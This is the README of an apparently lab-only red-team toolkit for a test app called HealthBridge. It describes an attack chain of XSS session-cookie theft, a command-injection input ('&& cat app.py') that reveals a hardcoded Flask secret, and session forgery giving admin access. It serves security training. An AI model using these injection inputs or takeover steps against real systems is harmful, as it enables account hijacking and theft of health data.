# Red team tools — HealthBridge

Python offensive tooling voor de PHANTOM-MED aanvalsketen op de app-laag.
**Alleen voor de eigen, geautoriseerde HealthBridge-labomgeving.**

```bash
pip install -r requirements.txt
```

| Script | Doel | Kwetsbaarheid | MITRE |
|--------|------|---------------|-------|
| `live_capture.py` | Wacht op een echte login en vangt de session-cookie via XSS; neemt de sessie over | Reflected/stored XSS + cookie zonder HttpOnly | T1539, T1550.004 |
| `mitm_demo.py` | Geautomatiseerde end-to-end XSS-session-capture demo (deterministisch, geen browser nodig) | Stored XSS | T1539 |
| `session_demo.py` | Flask session forgery met het hardcoded secret → admin-overname | Hardcoded secret (CWE-798) | T1078 |

Uitgebreide uitleg en de volledige keten: **[`MITM_DEMO.md`](MITM_DEMO.md)**.

## Snelstart — volledige keten

```bash
# 1. Session capture via reflected XSS (wacht op login)
python live_capture.py --url http://localhost:8080 --vector reflected

# 2. Command injection op /diagnostics doe je handmatig in de browser
#    (bv. `&& cat app.py` → onthult het hardcoded secret 'healthbridge2024')

# 3. Finale: session forgery met het gevonden secret → admin zonder wachtwoord
python session_demo.py --secret healthbridge2024 --user admin --url http://localhost:8080
```

> De XSS-payloads exfiltreren **uitsluitend de session-cookie**, nooit wachtwoorden —
> een bewuste scope-beperking.
